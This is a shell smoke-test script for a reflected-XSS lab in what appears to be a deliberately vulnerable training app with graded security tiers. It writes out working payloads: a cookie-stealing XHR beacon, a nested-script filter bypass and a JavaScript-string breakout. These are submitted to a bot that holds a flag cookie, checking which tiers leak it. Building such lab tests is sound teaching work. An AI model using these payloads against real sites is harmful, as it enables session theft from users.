# Smoke test for lab 06 — Reflected XSS. Sourced by labs/smoke-test.sh.
#
# The exploit is end-to-end: craft an XSS payload into a /search?q= link, hand it to
# the support-agent bot via POST /api/report (the bot opens it in real Chromium carrying
# the flag cookie), then read the value its browser beacons back from /api/collected.
# low/medium/high must capture the injected flag; impossible must capture nothing.
SMOKE_CASES="low:flag medium:flag high:flag impossible:noflag"
# Negatives: a weaker/sibling payload at a stronger tier must NOT execute.
#   medium: the plain <script> low-trick is stripped.
#   high:   the medium nested-<script> is dead (body is entity-encoded).
SMOKE_NEG="medium high"

# The exfil primitive: steal the agent's document.cookie to the /collect beacon listener.
# (Real Chromium supports fetch/Image/XHR; XHR is used here and works everywhere.)
XHR="var x=new XMLHttpRequest();x.open('GET','/collect?c='+encodeURIComponent(document.cookie));x.send()"

urlenc() { node -e 'process.stdout.write(encodeURIComponent(process.argv[1]))' "$1"; }

# Send a crafted /search?q= link to the agent bot, then return any leaked FLAG.
_xss_try() { # base_url q_payload
  local B="$1" q="$2" enc
  enc="$(urlenc "$q")"
  curl -s -o /dev/null -X POST "$B/api/report" \
    -H 'content-type: application/json' --data "{\"url\":\"/search?q=${enc}\"}"
  curl -s "$B/api/collected" | grep -oE 'FLAG\{[^}]+\}' | head -1
}

smoke_solve() { # base_url level
  local B="$1" level="$2" q
  case "$level" in
    low)             q="<script>${XHR}</script>" ;;
    medium)          q="<scr<script>ipt>${XHR}</scr<script>ipt>" ;; # nested → survives one strip
    high|impossible) q="x\";${XHR};//" ;;                           # JS-string breakout
  esac
  _xss_try "$B" "$q"
}

smoke_block() { # base_url level  — payload that MUST be blocked at this tier
  local B="$1" level="$2" q
  case "$level" in
    medium) q="<script>${XHR}</script>" ;;                          # low trick, stripped
    high)   q="<scr<script>ipt>${XHR}</scr<script>ipt>" ;;          # nested script, dead in encoded body
  esac
  _xss_try "$B" "$q"
}
